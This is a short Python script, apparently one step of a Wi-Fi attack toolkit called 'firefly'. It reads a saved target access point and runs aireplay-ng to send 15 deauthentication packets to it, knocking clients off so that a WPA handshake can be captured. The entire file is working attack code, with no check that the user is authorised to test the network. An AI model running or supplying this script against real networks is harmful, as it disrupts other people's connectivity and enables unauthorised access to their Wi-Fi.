#!/usr/bin/env python3
import os
import sys
import time
import json
from rich.console import Console
from rich.panel import Panel
from utils import run, check_root, is_monitor_active, console

def main():
    check_root()
    
    # Check for current attack state
    attack_file = "/tmp/firefly_current_attack.json"
    if not os.path.exists(attack_file):
        console.print("[red]No capture session active. Run Option 3: Choose Target & Start Capture first.[/red]")
        sys.exit(1)
    
    with open(attack_file, 'r') as af:
        attack = json.load(af)
    
    bssid = attack['bssid']
    mon = attack['monitor']
    essid = attack['essid']
    
    if not is_monitor_active(mon):
        console.print(f"[red]Monitor mode not active on {mon}. Restart with Option 1.[/red]")
        sys.exit(1)

    console.print(f"[bold red]Sending 15 deauthentication packets to {essid} ({bssid})...[/bold red]")
    
    retcode, _, stderr = run(["aireplay-ng", "-0", "15", "-a", bssid, mon])
    if retcode == 0:
        console.print(f"[bold green]Success![/bold green] Deauth sent. Check Handshake with Option 5.")
    else:
        console.print(f"[bold red]Failed to send deauth. Stderr: {stderr}[/bold red]")

if __name__ == "__main__":
    main()
